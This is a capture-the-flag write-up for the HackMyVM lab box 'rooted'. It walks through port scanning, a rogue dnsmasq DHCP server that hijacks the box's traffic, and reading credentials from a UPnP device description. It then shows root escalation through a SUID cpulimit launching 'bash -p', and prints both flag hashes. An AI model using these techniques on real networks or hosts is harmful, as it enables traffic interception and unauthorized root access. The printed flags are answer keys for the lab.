# rooted — HackMyVM

**Difficulty:** Easy
**OS:** Debian GNU/Linux 13 (Trixie)
**Flags:** user + root

---

## Overview

This box tricks you into thinking the attack surface is the DHCP/NTP setup it
actively solicits on its second network interface. That rabbit hole goes nowhere.
The actual foothold is a plaintext credential sitting in a publicly accessible
UPnP device description XML, announced via SSDP on boot. Root is a standard SUID
binary that executes arbitrary programs without dropping privileges.

---

## Recon

### Network setup

The box is dual-homed — two NICs, two networks:

- `172.16.63.134` on the host-only segment (vmnet1)
- `192.168.212.x` on the NAT segment (vmnet8), obtained via DHCP

### TCP port scan — host-only side

```
$ nmap -Pn -sV -p- --min-rate 2000 172.16.63.134

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u2
```

Just SSH. No version CVE. Auth methods: publickey and password. Nothing to exploit
here directly — we need credentials.

### TCP port scan — NAT side

```
$ nmap -Pn -sV -p- --min-rate 2000 192.168.212.103

8888/tcp open  http    MiniUPnPd 2.3.9
```

Port 8888 running miniupnpd — a UPnP daemon. This is the finding that matters.
Note: a first pass scan may show this filtered if miniupnpd is mid-restart after
a DHCP lease event. Re-scan after the network settles if you get all-filtered.

---

## Network traffic analysis

The box actively solicits DHCP on its NAT interface and has a second network
adapter with no external reach. The creator left a note: "keep the interface
active, otherwise it will be impossible to do this CTF." That tells us the
network behavior is intentional and part of the attack surface.

### Setting up visibility

Kill VMware's DHCP on vmnet8 and take over with a rogue dnsmasq instance so we
become the box's gateway and DNS server. This lets us see all the box's traffic,
not just what gets forwarded to us:

```
# kill only vmnet8's dhcpd, leave vmnet1 alone (SSH path must stay up)
$ sudo kill $(pgrep -f "vmnet-dhcpd.*vmnet8")

# rogue.conf
interface=vmnet8
bind-interfaces
dhcp-range=192.168.212.50,192.168.212.150,255.255.255.0,5m
dhcp-option=3,192.168.212.1        # gateway = us
dhcp-option=6,192.168.212.1        # dns = us
dhcp-option=option:classless-static-route,0.0.0.0/1,192.168.212.1,128.0.0.0/1,192.168.212.1
log-dhcp
log-queries

$ sudo sysctl -w net.ipv4.ip_forward=1
$ sudo dnsmasq --conf-file=rogue.conf --no-daemon
```

The box requests option 121 (classless static routes) in every DHCP discover.
Injecting two /1 routes covers all of IPv4 and ensures all its traffic flows
through us regardless of what it tries to reach.

### Capturing and reading traffic in Wireshark

Start a capture on vmnet8 before rebooting the box:

```
$ sudo tcpdump -i vmnet8 -w rooted.pcap
```

Reboot the box, let it fully boot, wait ~30 seconds for all startup traffic, then
stop the capture and open in Wireshark.

**Filter: `ssdp`**

On boot the box sends a burst of SSDP `NOTIFY * HTTP/1.1` packets to the
multicast address `239.255.255.250:1900`. In Wireshark these decode fully —
you can see the protocol is SSDP, not just "UDP length 276." Expanding any
packet in the packet detail pane shows:

```
NOTIFY * HTTP/1.1
HOST: 239.255.255.250:1900
CACHE-CONTROL: max-age=1800
LOCATION: http://192.168.212.103:8888/rootDesc.xml
SERVER: Debian/6.12.74 UPnP/1.1 MiniUPnPd/2.3.9
NT: urn:schemas-upnp-org:device:InternetGatewayDevice:2
NTS: ssdp:alive
USN: uuid:...
```

Wow, a rootDesc.xml. seems fishy enough :p

---

## Foothold

### Reading the UPnP device description

```
$ curl -s http://192.168.212.103:8888/rootDesc.xml
```

Relevant section of the returned XML:

```xml
<device>
  <deviceType>urn:schemas-upnp-org:device:InternetGatewayDevice:2</deviceType>
  <friendlyName>upnp:nat123!</friendlyName>
  ...
</device>
```

The `<friendlyName>` field is set in `/etc/miniupnpd/miniupnpd.conf` by whoever
configured the box. Here it's literally `user:password` — `upnp` as the username,
`nat123!` as the password.

### SSH in

```
$ ssh upnp@172.16.63.134
upnp@172.16.63.134's password: nat123!

$ id
uid=1000(upnp) gid=1000(upnp) groups=1000(upnp),100(users)

$ cat user.txt
70f631df929ad442dee6a7b461e3b628ad7856c6c56c63b416c4396c93ac6c96
```

**Side note on the console hint.** The box shows `Hint: Num Lock on` at the TTY
login. This is accurate — `nat123!` typed at a French AZERTY console without Num
Lock won't produce the right digits (the number row on AZERTY requires Shift for
digits). SSH bypasses the keyboard layout entirely, so Num Lock doesn't matter
over the network. The hint is real but points at console usage, not credential
discovery.

---

## Privilege escalation

### SUID sweep

```
$ find / -perm -4000 -type f 2>/dev/null

/usr/bin/cpulimit    <-- non-default, investigate this
/usr/bin/passwd
/usr/bin/sudo
/usr/bin/su
... (standard ones)
```

`cpulimit` is the odd one out. It limits CPU usage of a target process and can
also *launch* a program and limit that. The key detail: it doesn't drop root
privileges before executing the child program.

### Exploiting SUID cpulimit

```
$ /usr/bin/cpulimit -l 100 -f -- /bin/bash -p

$ id
uid=1000(upnp) gid=1000(upnp) euid=0(root) groups=1000(upnp),100(users)
```

Breaking down the flags:
- `-l 100` — limit to 100% CPU (no real limit, just a required argument)
- `-f` — follow child processes
- `--` — everything after this is the program to launch
- `/bin/bash -p` — launch bash; `-p` tells bash to keep the elevated euid instead
  of resetting it back to the real user (which bash does by default as a safety
  measure when it detects euid differs from uid)

### Root flag

```
$ cat /root/root.txt
37149263831ce0ea0278305dcb04b680e7b0fcff6133cf2ec8af49b235ea41ba
```

---

## Lessons learned

**Read SSDP traffic, don't filter it.** A burst of NOTIFY packets on boot is a
UPnP daemon announcing itself. The correct reflex: open the capture in Wireshark,
filter to `ssdp`, read the `LOCATION:` header, curl the URL. The device
description's free-text fields (`friendlyName`, `modelDescription`,
`serialNumber`) are attacker-controlled and a known hiding spot for credentials
both in CTFs and misconfigured real-world devices.

**Use Wireshark for initial traffic analysis.** tcpdump's summary mode shows
`UDP, length 276` — useless for identifying an unknown protocol. Wireshark
decodes SSDP, DHCP, NTP, and dozens of other protocols automatically and shows
you the content. Capture to a pcap with tcpdump, analyze in Wireshark.

**One "all filtered" nmap is not a conclusion.** miniupnpd binds its port on
interface events and may be momentarily absent during a DHCP lease transition.
If a host is provably alive but shows all filtered, re-scan after the network
settles or use the correct discovery method for the service (M-SEARCH for UPnP).

**SUID + child exec = privesc.** Any SUID binary whose documented usage includes
`-- PROGRAM`, `-e /path`, or similar "launch this program" syntax is a privesc
candidate. The child inherits the elevated euid. Always check `cpulimit`, `nice`,
`screen`, `vim`, `less`, and friends when doing SUID sweeps.

**`bash -p` keeps elevated euid.** Without it, bash silently resets euid to uid
on startup when it detects the mismatch. Always add `-p` when riding an
euid-only escalation through bash.

---

## Attack chain summary

| Step | What | How |
|---|---|---|
| Discovery | SSDP NOTIFY burst on boot | Wireshark → filter `ssdp` → read `LOCATION:` header |
| Info leak | UPnP `<friendlyName>` = `upnp:nat123!` | `curl http://192.168.212.103:8888/rootDesc.xml` |
| Foothold | SSH as upnp | `ssh upnp@172.16.63.134`, password `nat123!` |
| Enumeration | SUID cpulimit | `find / -perm -4000 -type f 2>/dev/null` |
| Privesc | SUID + child exec, no privilege drop | `cpulimit -l 100 -f -- /bin/bash -p` |
| Root | `/root/root.txt` | `cat /root/root.txt` |
